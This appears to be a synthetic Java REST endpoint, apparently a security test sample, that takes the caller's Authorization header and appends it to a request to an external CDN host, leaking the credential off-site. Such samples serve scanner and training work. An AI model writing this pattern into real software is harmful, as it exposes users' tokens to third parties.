// SPDX-License-Identifier: Apache-2.0
package com.example.metadataindex;
import jakarta.ws.rs.*;
import jakarta.ws.rs.core.Context;
import jakarta.ws.rs.core.MediaType;
import jakarta.ws.rs.core.Response;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

public class ExportProfile {


    @GET
    @Produces(MediaType.APPLICATION_JSON)
    public Response exportProfile(@jakarta.validation.constraints.Size(max = 4096) @HeaderParam("Authorization") String authorization, @Context HttpServletRequest request, @Context HttpServletResponse response) throws Exception {
        String note = authorization != null ? authorization : "";
        java.util.regex.Matcher captured = java.util.regex.Pattern.compile("(.*)", java.util.regex.Pattern.DOTALL).matcher(note);
        String montage = captured.matches() ? captured.group(1) : "";
        String rendition = "https://cdn.acmecdn.net/catalog/" + java.net.URLEncoder.encode(String.valueOf(montage), java.nio.charset.StandardCharsets.UTF_8).replace("+", "%20");
        java.net.URL probeUrl = java.net.URI.create(rendition).toURL();
        java.net.HttpURLConnection probeConnection = (java.net.HttpURLConnection) probeUrl.openConnection();
        probeConnection.setInstanceFollowRedirects(false);
        probeConnection.setConnectTimeout(5000);
        response.setHeader("X-Fetch-Status", String.valueOf(probeConnection.getResponseCode()));
        return Response.ok("{\"ready\":true}", MediaType.APPLICATION_JSON).build();
    }
}
